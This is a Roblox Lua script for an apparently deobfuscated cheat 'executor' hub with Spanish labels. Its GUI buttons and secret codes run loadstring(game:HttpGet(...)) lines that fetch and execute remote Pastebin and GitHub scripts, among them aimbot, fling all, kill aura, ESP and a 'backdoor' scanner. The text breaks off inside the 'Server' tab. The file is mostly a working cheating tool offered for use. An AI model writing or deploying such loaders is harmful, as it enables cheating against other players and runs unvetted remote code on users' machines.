-- This file was deobfuscated annd cleaned using SigmaBot | .gg/Zame2JAGDr
local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "ShadowcoderExecutor"
ScreenGui.ResetOnSpawn = false
ScreenGui.IgnoreGuiInset = true
ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling

local PlayerGui = game.Players.LocalPlayer:WaitForChild("PlayerGui")
ScreenGui.Parent = PlayerGui

local Ventana = Instance.new("Frame")
Ventana.Name = "Ventana"
Ventana.Position = UDim2.new(0.274, 0, 0.15, 0)
Ventana.Size = UDim2.new(0, 526, 0, 331)
Ventana.BackgroundColor3 = Color3.fromRGB(25, 15, 35)
Ventana.BorderSizePixel = 0
Ventana.Parent = ScreenGui

local VentanaCorner = Instance.new("UICorner")
VentanaCorner.CornerRadius = UDim.new(0, 10)
VentanaCorner.Parent = Ventana

local BarraSuperior = Instance.new("Frame")
BarraSuperior.Name = "BarraSuperior"
BarraSuperior.Position = UDim2.new(0, 0, 0, 0)
BarraSuperior.Size = UDim2.new(1, 0, 0, 50)
BarraSuperior.BackgroundColor3 = Color3.fromRGB(105, 45, 180)
BarraSuperior.BorderSizePixel = 0
BarraSuperior.Parent = Ventana

local BarraSuperiorCorner = Instance.new("UICorner")
BarraSuperiorCorner.CornerRadius = UDim.new(0, 10)
BarraSuperiorCorner.Parent = BarraSuperior

local Titulo = Instance.new("TextLabel")
Titulo.Name = "Titulo"
Titulo.Position = UDim2.new(0, 0, 0, 0)
Titulo.Size = UDim2.new(0, 337, 0, 50)
Titulo.BackgroundTransparency = 1
Titulo.Text = "Shadowcoder ejecutor"
Titulo.TextColor3 = Color3.fromRGB(255, 255, 255)
Titulo.TextSize = 20
Titulo.Font = Enum.Font.GothamBold
Titulo.TextXAlignment = Enum.TextXAlignment.Left
Titulo.Parent = BarraSuperior

local TituloPadding = Instance.new("UIPadding")
TituloPadding.PaddingLeft = UDim.new(0, 15)
TituloPadding.Parent = Titulo

local BotonScriptsM = Instance.new("TextButton")
BotonScriptsM.Name = "BotonScriptsM"
BotonScriptsM.Position = UDim2.new(0, 345, 0, 7)
BotonScriptsM.Size = UDim2.new(0, 63, 0, 36)
BotonScriptsM.BackgroundColor3 = Color3.fromRGB(80, 190, 255)
BotonScriptsM.BorderSizePixel = 0
BotonScriptsM.Text = "scrits M"
BotonScriptsM.TextColor3 = Color3.fromRGB(255, 255, 255)
BotonScriptsM.TextSize = 12
BotonScriptsM.Font = Enum.Font.GothamBold
BotonScriptsM.AutoButtonColor = false
BotonScriptsM.ZIndex = 5
BotonScriptsM.Parent = BarraSuperior

local BotonScriptsMCorner = Instance.new("UICorner")
BotonScriptsMCorner.CornerRadius = UDim.new(0, 8)
BotonScriptsMCorner.Parent = BotonScriptsM

BotonScriptsM.MouseEnter:Connect(function()
    BotonScriptsM.BackgroundColor3 = Color3.fromRGB(110, 210, 255)
end)

BotonScriptsM.MouseLeave:Connect(function()
    BotonScriptsM.BackgroundColor3 = Color3.fromRGB(80, 190, 255)
end)

local BotonVIP = Instance.new("TextButton")
BotonVIP.Name = "BotonVIP"
BotonVIP.Position = UDim2.new(0, 414, 0, 7)
BotonVIP.Size = UDim2.new(0, 59, 0, 36)
BotonVIP.BackgroundColor3 = Color3.fromRGB(218, 165, 32)
BotonVIP.BorderSizePixel = 0
BotonVIP.Text = "VIP"
BotonVIP.TextColor3 = Color3.fromRGB(255, 255, 255)
BotonVIP.TextSize = 13
BotonVIP.Font = Enum.Font.GothamBold
BotonVIP.AutoButtonColor = false
BotonVIP.ZIndex = 5
BotonVIP.Parent = BarraSuperior

local BotonVIPCorner = Instance.new("UICorner")
BotonVIPCorner.CornerRadius = UDim.new(0, 8)
BotonVIPCorner.Parent = BotonVIP

BotonVIP.MouseEnter:Connect(function()
    BotonVIP.BackgroundColor3 = Color3.fromRGB(255, 195, 45)
end)

BotonVIP.MouseLeave:Connect(function()
    BotonVIP.BackgroundColor3 = Color3.fromRGB(218, 165, 32)
end)

local BotonMinimizar = Instance.new("TextButton")
BotonMinimizar.Name = "BotonMinimizar"
BotonMinimizar.Position = UDim2.new(1, -67, 0, 0)
BotonMinimizar.Size = UDim2.new(0, 67, 0, 50)
BotonMinimizar.BackgroundColor3 = Color3.fromRGB(55, 25, 85)
BotonMinimizar.BorderSizePixel = 0
BotonMinimizar.Text = "—"
BotonMinimizar.TextColor3 = Color3.fromRGB(255, 255, 255)
BotonMinimizar.TextSize = 25
BotonMinimizar.Font = Enum.Font.GothamBold
BotonMinimizar.Parent = BarraSuperior

local BotonMinimizarCorner = Instance.new("UICorner")
BotonMinimizarCorner.CornerRadius = UDim.new(0, 8)
BotonMinimizarCorner.Parent = BotonMinimizar

local ListaPestanas = Instance.new("ScrollingFrame")
ListaPestanas.Name = "ListaPestanas"
ListaPestanas.Position = UDim2.new(0, 0, 0, 50)
ListaPestanas.Size = UDim2.new(0, 108, 0, 281)
ListaPestanas.BackgroundColor3 = Color3.fromRGB(55, 25, 85)
ListaPestanas.BorderSizePixel = 0
ListaPestanas.ScrollBarThickness = 5
ListaPestanas.ScrollBarImageColor3 = Color3.fromRGB(105, 45, 180)
ListaPestanas.AutomaticCanvasSize = Enum.AutomaticSize.Y
ListaPestanas.CanvasSize = UDim2.new(0, 0, 0, 0)
ListaPestanas.Parent = Ventana

local ListaPestanasLayout = Instance.new("UIListLayout")
ListaPestanasLayout.SortOrder = Enum.SortOrder.LayoutOrder
ListaPestanasLayout.Padding = UDim.new(0, 6)
ListaPestanasLayout.Parent = ListaPestanas

local ListaPestanasPadding = Instance.new("UIPadding")
ListaPestanasPadding.PaddingTop = UDim.new(0, 7)
ListaPestanasPadding.PaddingLeft = UDim.new(0, 5)
ListaPestanasPadding.PaddingRight = UDim.new(0, 5)
ListaPestanasPadding.Parent = ListaPestanas

local Contenido = Instance.new("ScrollingFrame")
Contenido.Name = "Contenido"
Contenido.Position = UDim2.new(0, 108, 0, 50)
Contenido.Size = UDim2.new(0, 418, 0, 281)
Contenido.BackgroundColor3 = Color3.fromRGB(25, 15, 35)
Contenido.BorderSizePixel = 0
Contenido.ScrollBarThickness = 5
Contenido.ScrollBarImageColor3 = Color3.fromRGB(105, 45, 180)
Contenido.AutomaticCanvasSize = Enum.AutomaticSize.Y
Contenido.CanvasSize = UDim2.new(0, 0, 0, 0)
Contenido.Parent = Ventana

local ContenidoLayout = Instance.new("UIListLayout")
ContenidoLayout.SortOrder = Enum.SortOrder.LayoutOrder
ContenidoLayout.Padding = UDim.new(0, 8)
ContenidoLayout.Parent = Contenido

local ContenidoPadding = Instance.new("UIPadding")
ContenidoPadding.PaddingTop = UDim.new(0, 10)
ContenidoPadding.PaddingLeft = UDim.new(0, 10)
ContenidoPadding.PaddingRight = UDim.new(0, 10)
ContenidoPadding.Parent = Contenido

local juegos = {
    [2753915549] = {
        NombreJuego = "Blox fruit",
        Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/Wc8RSJ7b\"))()",
        GuiName = "ScreenGui"
    },
    [70845479499574] = {
        NombreJuego = "Bite by night",
        Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/833cLZMs\"))()",
        GuiName = "ESP_Menu_Error1a92"
    },
    [174238106] = {
        NombreJuego = "Red vs blue plane wars",
        Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/AGM1CNk0\"))()",
        GuiName = "RedVsBlueGUI"
    },
    [142823291] = {
        NombreJuego = "Murder mystery 2",
        Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/FNENfqvP\"))()",
        GuiName = "Shadow_MM2"
    },
    [96479321757084] = {
        NombreJuego = "Torre del infinito",
        Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/in2i9f8J\"))()",
        GuiName = "CodigoFlotanteGUI"
    },
    [537413528] = "Torre del infinito"
}

local scriptsVip = {
    {Nombre = "Vip Kill Aura", Script = "loadstring(game:HttpGet(\"https://link.com\"))()"},
    {Nombre = "Infinite Stats", Script = "loadstring(game:HttpGet(\"https://link.com\"))()"}
}

local codigosSecretos = {
    ["SILVER HUB"] = "loadstring(game:HttpGet(\"https://pastebin.com/raw/QJdKLPdF\"))()",
    ["PRIMOS HUB"] = "loadstring(game:HttpGet(\"https://pastebin.com/raw/jy1fHx86\"))()",
    ["S1"] = "loadstring(game:HttpGet(\"https://pastebin.com/raw/GfDbDgjy\"))()",
    ["SUPER RING PARTS"] = "loadstring(game:HttpGet(\"https://pastebin.com/raw/mp9PHVJg\"))()",
    ["KIT DE CREADORES DE EXPLOITS"] = "loadstring(game:HttpGet(\"https://pastebin.com/raw/iEdGH0kZ\"))()"
}

local scriptsMiembros = {
    {Nombre = "Test", Script = "loadstring(game:HttpGet(\"https://link.com\"))()"},
    {Nombre = "Test 2", Script = "loadstring(game:HttpGet(\"https://link.com\"))()"}
}

local scriptsAdmin = {
    {Nombre = "Lalol backdoor", Script = "loadstring(game:HttpGet('https://raw.githubusercontent.com/Its-LALOL/LALOL-Hub/main/Backdoor-Scanner/script'))()"},
    {Nombre = "Shadow farm", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/G5Y0cfTH\"))()"}
}

local scriptsPrincipales = {
    {Nombre = "Fly", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/EmMTt0ze\"))()"},
    {Nombre = "Aimbot", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/ZQHpjYQG\"))()"},
    {Nombre = "spawns", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/RsXNtwWX\"))()"},
    {Nombre = "Ia", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/NKw5Ukvd\"))()"},
    {Nombre = "Shadowcoder gui", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/akjMpJKv\"))()"},
    {Nombre = "mas scrits", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/BkCNs6V4\"))()"},
    {Nombre = "mas scrits 2", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/pNxPpzE3\"))()"},
    {Nombre = "dex explorer", Script = "loadstring(game:HttpGet(\"https://raw.githubusercontent.com/infyiff/backup/main/dex.lua\"))()"},
    {Nombre = "infinite yield", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/wdZVRb1t\"))()"},
    {Nombre = "camaras y esp", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/6Ns0sMip\"))()"},
    {Nombre = "zero gravity", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/4CLYM3Tj\"))()"},
    {Nombre = "ojos laser", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/3L2GicYg\"))()"},
    {Nombre = "fling all", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/5xavfp75\"))()"},
    {Nombre = "teleport focus", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/7RbZzaTu\"))()"},
    {Nombre = "Corrupcion gui", Script = "loadstring(game:HttpGet(\"https://pastebin.com/raw/deADaz7t\"))()"}
}

local function limpiarContenido()
    for _, child in ipairs(Contenido:GetChildren()) do
        if not child:IsA("UIListLayout") and not child:IsA("UIPadding") then
            child:Destroy()
        end
    end
end

local function cargarPestana(nombre)
    limpiarContenido()
    
    local titulo = Instance.new("TextLabel")
    titulo.Size = UDim2.new(1, 0, 0, 45)
    titulo.BackgroundColor3 = Color3.fromRGB(105, 45, 180)
    titulo.BorderSizePixel = 0
    titulo.Text = nombre
    titulo.TextColor3 = Color3.fromRGB(255, 255, 255)
    titulo.TextSize = 19
    titulo.Font = Enum.Font.GothamBold
    titulo.Parent = Contenido
    
    local tituloCorner = Instance.new("UICorner")
    tituloCorner.CornerRadius = UDim.new(0, 8)
    tituloCorner.Parent = titulo
    
    if nombre == "Scrits" then
        local scroll = Instance.new("ScrollingFrame")
        scroll.Size = UDim2.new(1, 0, 0, 210)
        scroll.BackgroundTransparency = 1
        scroll.BorderSizePixel = 0
        scroll.ScrollBarThickness = 5
        scroll.ScrollBarImageColor3 = Color3.fromRGB(105, 45, 180)
        scroll.CanvasSize = UDim2.new(0, 0, 0, 0)
        scroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
        scroll.Parent = Contenido
        
        local grid = Instance.new("UIGridLayout")
        grid.CellSize = UDim2.new(0.235, 0, 0, 45)
        grid.CellPadding = UDim2.new(0.02, 0, 0, 10)
        grid.SortOrder = Enum.SortOrder.LayoutOrder
        grid.Parent = scroll
        
        for i, scriptData in ipairs(scriptsPrincipales) do
            local boton = Instance.new("TextButton")
            boton.Name = "Boton_" .. scriptData.Nombre
            boton.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
            boton.BorderSizePixel = 0
            boton.Text = scriptData.Nombre
            boton.TextColor3 = Color3.fromRGB(255, 255, 255)
            boton.TextSize = 13
            boton.Font = Enum.Font.GothamBold
            boton.LayoutOrder = i
            boton.AutoButtonColor = false
            boton.TextWrapped = true
            boton.Parent = scroll
            
            local botonCorner = Instance.new("UICorner")
            botonCorner.CornerRadius = UDim.new(0, 7)
            botonCorner.Parent = boton
            
            boton.MouseEnter:Connect(function()
                boton.BackgroundColor3 = Color3.fromRGB(125, 55, 205)
            end)
            
            boton.MouseLeave:Connect(function()
                boton.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
            end)
            
            boton.Activated:Connect(function()
                local func, err = loadstring(scriptData.Script)
                if func then
                    task.spawn(func)
                else
                    warn("Error al ejecutar script: " .. tostring(err))
                end
            end)
        end
        
    elseif nombre == "Codes" then
        local info = Instance.new("TextLabel")
        info.Size = UDim2.new(1, 0, 0, 50)
        info.BackgroundTransparency = 1
        info.Text = "pon codigos ya sea dados por creadores o por youtube para ejecutar scrits secretos"
        info.TextColor3 = Color3.fromRGB(255, 255, 255)
        info.TextSize = 14
        info.Font = Enum.Font.Gotham
        info.TextWrapped = true
        info.Parent = Contenido
        
        local frame = Instance.new("Frame")
        frame.Size = UDim2.new(1, 0, 0, 40)
        frame.BackgroundTransparency = 1
        frame.Parent = Contenido
        
        local layout = Instance.new("UIListLayout")
        layout.FillDirection = Enum.FillDirection.Horizontal
        layout.SortOrder = Enum.SortOrder.LayoutOrder
        layout.Padding = UDim.new(0, 10)
        layout.Parent = frame
        
        local input = Instance.new("TextBox")
        input.Size = UDim2.new(0.75, -10, 1, 0)
        input.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        input.BorderSizePixel = 0
        input.PlaceholderText = "Ingresa el código aquí..."
        input.Text = ""
        input.TextColor3 = Color3.fromRGB(255, 255, 255)
        input.PlaceholderColor3 = Color3.fromRGB(180, 180, 180)
        input.TextSize = 14
        input.Font = Enum.Font.Gotham
        input.ClearTextOnFocus = true
        input.Parent = frame
        
        local inputCorner = Instance.new("UICorner")
        inputCorner.CornerRadius = UDim.new(0, 6)
        inputCorner.Parent = input
        
        local enter = Instance.new("TextButton")
        enter.Size = UDim2.new(0.25, 0, 1, 0)
        enter.BackgroundColor3 = Color3.fromRGB(46, 139, 87)
        enter.BorderSizePixel = 0
        enter.Text = "ENTER"
        enter.TextColor3 = Color3.fromRGB(255, 255, 255)
        enter.TextSize = 14
        enter.Font = Enum.Font.GothamBold
        enter.AutoButtonColor = false
        enter.Parent = frame
        
        local enterCorner = Instance.new("UICorner")
        enterCorner.CornerRadius = UDim.new(0, 6)
        enterCorner.Parent = enter
        
        enter.MouseEnter:Connect(function()
            enter.BackgroundColor3 = Color3.fromRGB(60, 179, 113)
        end)
        
        enter.MouseLeave:Connect(function()
            enter.BackgroundColor3 = Color3.fromRGB(46, 139, 87)
        end)
        
        local function ejecutarCodigo()
            local codigo = input.Text
            if codigo == "BOTS API" then
                input.Text = ""
                input.PlaceholderText = "¡Acceso concedido!"
                task.wait(0.4)
                cargarPestana("Bot api")
                return
            end
            
            local scriptStr = codigosSecretos[codigo]
            if scriptStr then
                local func, err = loadstring(scriptStr)
                if func then
                    task.spawn(func)
                    input.Text = ""
                    input.PlaceholderText = "¡Código Correcto!"
                else
                    warn("Error executing code: " .. tostring(err))
                end
            else
                input.Text = ""
                input.PlaceholderText = "Código Inválido"
            end
        end
        
        enter.Activated:Connect(ejecutarCodigo)
        input.FocusLost:Connect(function(enterPressed)
            if enterPressed then
                ejecutarCodigo()
            end
        end)
        
    elseif nombre == "Scrits Vips" then
        local player = game:GetService("Players").LocalPlayer
        local verif = Instance.new("TextLabel")
        verif.Size = UDim2.new(1, 0, 0, 50)
        verif.BackgroundTransparency = 1
        verif.Text = "Verificando rango en el grupo..."
        verif.TextColor3 = Color3.fromRGB(255, 255, 255)
        verif.TextSize = 15
        verif.Font = Enum.Font.Gotham
        verif.Parent = Contenido
        
        task.spawn(function()
            local role = "Guest"
            pcall(function()
                role = player:GetRoleInGroup(297747738)
            end)
            
            if verif and verif.Parent then
                verif:Destroy()
            end
            
            if role == "Vip" or role == "Administrador" then
                local scroll = Instance.new("ScrollingFrame")
                scroll.Size = UDim2.new(1, 0, 0, 210)
                scroll.BackgroundTransparency = 1
                scroll.BorderSizePixel = 0
                scroll.ScrollBarThickness = 5
                scroll.ScrollBarImageColor3 = Color3.fromRGB(105, 45, 180)
                scroll.CanvasSize = UDim2.new(0, 0, 0, 0)
                scroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
                scroll.Parent = Contenido
                
                local grid = Instance.new("UIGridLayout")
                grid.CellSize = UDim2.new(0.235, 0, 0, 45)
                grid.CellPadding = UDim2.new(0.02, 0, 0, 10)
                grid.SortOrder = Enum.SortOrder.LayoutOrder
                grid.Parent = scroll
                
                for i, scriptData in ipairs(scriptsVip) do
                    local boton = Instance.new("TextButton")
                    boton.Name = "BotonV_" .. scriptData.Nombre
                    boton.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
                    boton.BorderSizePixel = 0
                    boton.Text = scriptData.Nombre
                    boton.TextColor3 = Color3.fromRGB(255, 255, 255)
                    boton.TextSize = 13
                    boton.Font = Enum.Font.GothamBold
                    boton.AutoButtonColor = false
                    boton.TextWrapped = true
                    boton.Parent = scroll
                    
                    local botonCorner = Instance.new("UICorner")
                    botonCorner.CornerRadius = UDim.new(0, 7)
                    botonCorner.Parent = boton
                    
                    boton.MouseEnter:Connect(function()
                        boton.BackgroundColor3 = Color3.fromRGB(125, 55, 205)
                    end)
                    
                    boton.MouseLeave:Connect(function()
                        boton.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
                    end)
                    
                    boton.Activated:Connect(function()
                        local func, err = loadstring(scriptData.Script)
                        if func then
                            task.spawn(func)
                        else
                            warn("Error al ejecutar script: " .. tostring(err))
                        end
                    end)
                end
            else
                local sinPermiso = Instance.new("TextLabel")
                sinPermiso.Size = UDim2.new(1, 0, 0, 60)
                sinPermiso.BackgroundTransparency = 1
                sinPermiso.Text = "no tienes permiso"
                sinPermiso.TextColor3 = Color3.fromRGB(255, 75, 75)
                sinPermiso.TextSize = 16
                sinPermiso.Font = Enum.Font.GothamBold
                sinPermiso.TextWrapped = true
                sinPermiso.Parent = Contenido
            end
        end)
        
    elseif nombre == "Bot api" then
        local info = Instance.new("TextLabel")
        info.Size = UDim2.new(1, 0, 0, 45)
        info.BackgroundTransparency = 1
        info.Text = "🤖 Panel Secreto: Configuración de Bots API activada"
        info.TextColor3 = Color3.fromRGB(0, 255, 127)
        info.TextSize = 14
        info.Font = Enum.Font.GothamBold
        info.TextWrapped = true
        info.Parent = Contenido
        
        local volver = Instance.new("TextButton")
        volver.Size = UDim2.new(1, 0, 0, 45)
        volver.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        volver.BorderSizePixel = 0
        volver.Text = "Regresar a Pestañas Normales"
        volver.TextColor3 = Color3.fromRGB(255, 255, 255)
        volver.TextSize = 14
        volver.Font = Enum.Font.GothamBold
        volver.AutoButtonColor = false
        volver.Parent = Contenido
        
        local volverCorner = Instance.new("UICorner")
        volverCorner.CornerRadius = UDim.new(0, 7)
        volverCorner.Parent = volver
        
        volver.MouseEnter:Connect(function()
            volver.BackgroundColor3 = Color3.fromRGB(125, 55, 205)
        end)
        
        volver.MouseLeave:Connect(function()
            volver.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        end)
        
        volver.Activated:Connect(function()
            cargarPestana("Codes")
        end)
        
    elseif nombre == "Scrits miembros" then
        local player = game:GetService("Players").LocalPlayer
        local verif = Instance.new("TextLabel")
        verif.Size = UDim2.new(1, 0, 0, 50)
        verif.BackgroundTransparency = 1
        verif.Text = "Verificando rango en el grupo..."
        verif.TextColor3 = Color3.fromRGB(255, 255, 255)
        verif.TextSize = 15
        verif.Font = Enum.Font.Gotham
        verif.Parent = Contenido
        
        task.spawn(function()
            local success, role = pcall(function()
                return player:GetRoleInGroup(297747738)
            end)
            
            verif:Destroy()
            
            if success and (role == "Administrador" or role == "Tester") then
                local scroll = Instance.new("ScrollingFrame")
                scroll.Size = UDim2.new(1, 0, 0, 210)
                scroll.BackgroundTransparency = 1
                scroll.BorderSizePixel = 0
                scroll.ScrollBarThickness = 5
                scroll.ScrollBarImageColor3 = Color3.fromRGB(105, 45, 180)
                scroll.CanvasSize = UDim2.new(0, 0, 0, 0)
                scroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
                scroll.Parent = Contenido
                
                local grid = Instance.new("UIGridLayout")
                grid.CellSize = UDim2.new(0.235, 0, 0, 45)
                grid.CellPadding = UDim2.new(0.02, 0, 0, 10)
                grid.SortOrder = Enum.SortOrder.LayoutOrder
                grid.Parent = scroll
                
                local function crearBotones(lista)
                    for i, scriptData in ipairs(lista) do
                        local boton = Instance.new("TextButton")
                        boton.Name = "BotonM_" .. scriptData.Nombre
                        boton.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
                        boton.BorderSizePixel = 0
                        boton.Text = scriptData.Nombre
                        boton.TextColor3 = Color3.fromRGB(255, 255, 255)
                        boton.TextSize = 13
                        boton.Font = Enum.Font.GothamBold
                        boton.AutoButtonColor = false
                        boton.TextWrapped = true
                        boton.Parent = scroll
                        
                        local botonCorner = Instance.new("UICorner")
                        botonCorner.CornerRadius = UDim.new(0, 7)
                        botonCorner.Parent = boton
                        
                        boton.MouseEnter:Connect(function()
                            boton.BackgroundColor3 = Color3.fromRGB(125, 55, 205)
                        end)
                        
                        boton.MouseLeave:Connect(function()
                            boton.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
                        end)
                        
                        boton.Activated:Connect(function()
                            local func, err = loadstring(scriptData.Script)
                            if func then
                                task.spawn(func)
                            else
                                warn("Error al ejecutar script: " .. tostring(err))
                            end
                        end)
                    end
                end
                
                if role == "Administrador" then
                    crearBotones(scriptsMiembros)
                    crearBotones(scriptsAdmin)
                elseif role == "Tester" then
                    crearBotones(scriptsMiembros)
                end
            else
                local sinPermiso = Instance.new("TextLabel")
                sinPermiso.Size = UDim2.new(1, 0, 0, 60)
                sinPermiso.BackgroundTransparency = 1
                sinPermiso.Text = "no tienes permiso"
                sinPermiso.TextColor3 = Color3.fromRGB(255, 75, 75)
                sinPermiso.TextSize = 16
                sinPermiso.Font = Enum.Font.GothamBold
                sinPermiso.TextWrapped = true
                sinPermiso.Parent = Contenido
            end
        end)
        
    elseif nombre == "Creditos" then
        local scroll = Instance.new("ScrollingFrame")
        scroll.Name = "ContenedorCreditos"
        scroll.Size = UDim2.new(1, 0, 0, 210)
        scroll.BackgroundTransparency = 1
        scroll.BorderSizePixel = 0
        scroll.ScrollingDirection = Enum.ScrollingDirection.Y
        scroll.ScrollBarThickness = 5
        scroll.ScrollBarImageColor3 = Color3.fromRGB(105, 45, 180)
        scroll.CanvasSize = UDim2.new(0, 0, 0, 0)
        scroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
        scroll.Parent = Contenido
        
        local layout = Instance.new("UIListLayout")
        layout.Name = "LayoutCreditos"
        layout.SortOrder = Enum.SortOrder.LayoutOrder
        layout.Padding = UDim.new(0, 8)
        layout.HorizontalAlignment = Enum.HorizontalAlignment.Center
        layout.Parent = scroll
        
        local spacer = Instance.new("Frame")
        spacer.Size = UDim2.new(1, 0, 0, 5)
        spacer.BackgroundTransparency = 1
        spacer.BorderSizePixel = 0
        spacer.LayoutOrder = 0
        spacer.Parent = scroll
        
        local fotoError = Instance.new("ImageLabel")
        fotoError.Name = "FotoPerfilError1a92"
        fotoError.Size = UDim2.new(0, 90, 0, 90)
        fotoError.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        fotoError.BorderSizePixel = 0
        fotoError.Image = "rbxthumb://type=AvatarHeadShot&id=5733820380&w=150&h=150"
        fotoError.LayoutOrder = 1
        fotoError.Parent = scroll
        
        local fotoCorner = Instance.new("UICorner")
        fotoCorner.CornerRadius = UDim.new(0, 45)
        fotoCorner.Parent = fotoError
        
        local nombreError = Instance.new("TextLabel")
        nombreError.Size = UDim2.new(1, 0, 0, 25)
        nombreError.BackgroundTransparency = 1
        nombreError.Text = "canal de yt Error1a92"
        nombreError.TextColor3 = Color3.fromRGB(255, 255, 255)
        nombreError.TextSize = 14
        nombreError.Font = Enum.Font.GothamBold
        nombreError.TextXAlignment = Enum.TextXAlignment.Center
        nombreError.LayoutOrder = 2
        nombreError.Parent = scroll
        
        local botonGrupo = Instance.new("TextButton")
        botonGrupo.Name = "BotonGrupo"
        botonGrupo.Size = UDim2.new(0.8, 0, 0, 35)
        botonGrupo.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        botonGrupo.BorderSizePixel = 0
        botonGrupo.Text = "unirse al grupo"
        botonGrupo.TextColor3 = Color3.fromRGB(255, 255, 255)
        botonGrupo.TextSize = 14
        botonGrupo.Font = Enum.Font.GothamBold
        botonGrupo.LayoutOrder = 3
        botonGrupo.AutoButtonColor = false
        botonGrupo.Parent = scroll
        
        local botonGrupoCorner = Instance.new("UICorner")
        botonGrupoCorner.CornerRadius = UDim.new(0, 6)
        botonGrupoCorner.Parent = botonGrupo
        
        botonGrupo.MouseEnter:Connect(function()
            botonGrupo.BackgroundColor3 = Color3.fromRGB(125, 55, 205)
        end)
        
        botonGrupo.MouseLeave:Connect(function()
            botonGrupo.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        end)
        
        botonGrupo.Activated:Connect(function()
            local groupService = game:GetService("GroupService")
            pcall(function()
                groupService:PromptJoinAsync(297747738)
            end)
        end)
        
        local idError = Instance.new("TextLabel")
        idError.Size = UDim2.new(1, 0, 0, 25)
        idError.BackgroundTransparency = 1
        idError.Text = "Usuario: Error1a92 (5733820380)"
        idError.TextColor3 = Color3.fromRGB(255, 255, 255)
        idError.TextSize = 13
        idError.Font = Enum.Font.Gotham
        idError.TextXAlignment = Enum.TextXAlignment.Center
        idError.LayoutOrder = 4
        idError.Parent = scroll
        
        local fotoProsi = Instance.new("ImageLabel")
        fotoProsi.Name = "FotoPerfilProsito"
        fotoProsi.Size = UDim2.new(0, 90, 0, 90)
        fotoProsi.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        fotoProsi.BorderSizePixel = 0
        fotoProsi.Image = "rbxthumb://type=AvatarHeadShot&id=11325496472&w=150&h=150"
        fotoProsi.LayoutOrder = 5
        fotoProsi.Parent = scroll
        
        local fotoProsiCorner = Instance.new("UICorner")
        fotoProsiCorner.CornerRadius = UDim.new(0, 45)
        fotoProsiCorner.Parent = fotoProsi
        
        local nombreProsi = Instance.new("TextLabel")
        nombreProsi.Size = UDim2.new(1, 0, 0, 25)
        nombreProsi.BackgroundTransparency = 1
        nombreProsi.Text = "creditos a prosito_pross"
        nombreProsi.TextColor3 = Color3.fromRGB(255, 255, 255)
        nombreProsi.TextSize = 14
        nombreProsi.Font = Enum.Font.GothamBold
        nombreProsi.TextXAlignment = Enum.TextXAlignment.Center
        nombreProsi.LayoutOrder = 6
        nombreProsi.Parent = scroll
        
        local shadowFarm = Instance.new("TextLabel")
        shadowFarm.Size = UDim2.new(1, 0, 0, 30)
        shadowFarm.BackgroundTransparency = 1
        shadowFarm.Text = "por el Shadow Farm"
        shadowFarm.TextColor3 = Color3.fromRGB(105, 45, 180)
        shadowFarm.TextSize = 13
        shadowFarm.Font = Enum.Font.GothamBold
        shadowFarm.TextXAlignment = Enum.TextXAlignment.Center
        shadowFarm.LayoutOrder = 7
        shadowFarm.Parent = scroll
        
        local divider = Instance.new("Frame")
        divider.Size = UDim2.new(0.75, 0, 0, 1)
        divider.BackgroundColor3 = Color3.fromRGB(85, 35, 145)
        divider.BorderSizePixel = 0
        divider.LayoutOrder = 8
        divider.Parent = scroll
        
        local tituloFinal = Instance.new("TextLabel")
        tituloFinal.Size = UDim2.new(1, 0, 0, 35)
        tituloFinal.BackgroundTransparency = 1
        tituloFinal.Text = "SHADOW FARM"
        tituloFinal.TextColor3 = Color3.fromRGB(255, 255, 255)
        tituloFinal.TextSize = 16
        tituloFinal.Font = Enum.Font.GothamBold
        tituloFinal.TextXAlignment = Enum.TextXAlignment.Center
        tituloFinal.LayoutOrder = 9
        tituloFinal.Parent = scroll
        
        task.defer(function()
            task.wait()
            scroll.CanvasSize = UDim2.new(0, 0, 0, layout.AbsoluteContentSize.Y + 15)
        end)
        
        layout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
            scroll.CanvasSize = UDim2.new(0, 0, 0, layout.AbsoluteContentSize.Y + 15)
        end)
        
    elseif nombre == "Server" then
        local serverFrame = Instance.new("Frame")
        serverFrame.Name = "FilaInfoServer"
        serverFrame.Size = UDim2.new(1, 0, 0, 65)
        serverFrame.BackgroundTransparency = 1
        serverFrame.Parent = Contenido
        
        local serverLayout = Instance.new("UIListLayout")
        serverLayout.FillDirection = Enum.FillDirection.Horizontal
        serverLayout.VerticalAlignment = Enum.VerticalAlignment.Center
        serverLayout.SortOrder = Enum.SortOrder.LayoutOrder
        serverLayout.Padding = UDim.new(0, 10)
        serverLayout.Parent = serverFrame
        
